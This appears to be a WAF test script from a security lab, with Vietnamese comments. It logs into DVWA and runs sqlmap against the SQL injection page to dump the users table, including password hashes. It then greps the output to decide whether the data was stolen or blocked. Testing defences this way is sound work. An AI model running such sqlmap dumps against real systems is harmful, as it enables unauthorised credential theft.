#!/bin/sh
# Kich ban 1 - Danh cap du lieu bang SQL Injection (cong cu sqlmap).
# Muc tieu: trich bang `users` cua DVWA (ten dang nhap + hash mat khau) qua trang SQLi.
# TAT WAF: ky vong lay duoc du lieu.  BAT WAF: ky vong bi chan (403), sqlmap that bai.
. /attack/lib.sh
dvwa_login || { echo "RESULT=login_failed"; exit 0; }

URL="$BASE/vulnerabilities/sqli/?id=1&Submit=Submit"
echo "=== sqlmap tan cong: $URL"
sqlmap -u "$URL" --cookie="$SESSION" \
  --batch --flush-session --disable-coloring \
  --dbms=mysql --technique=BU --level=2 --risk=2 \
  -D dvwa -T users --dump 2>&1 | tee /tmp/sqlmap.out

echo "----------------------------------------"
# Danh gia tu dong: co lay duoc hash mat khau khong?
if grep -qiE "password|5f4dcc3b5aa765d61d8327deb882cf99|admin.*[0-9a-f]{32}" /tmp/sqlmap.out \
   && grep -qi "Database: dvwa" /tmp/sqlmap.out; then
  echo "RESULT=DATA_STOLEN  (sqlmap doc duoc bang users)"
elif grep -qiE "403|Forbidden|became unreachable|not injectable|all tested parameters" /tmp/sqlmap.out; then
  echo "RESULT=BLOCKED  (sqlmap khong khai thac duoc)"
else
  echo "RESULT=UNKNOWN"
fi
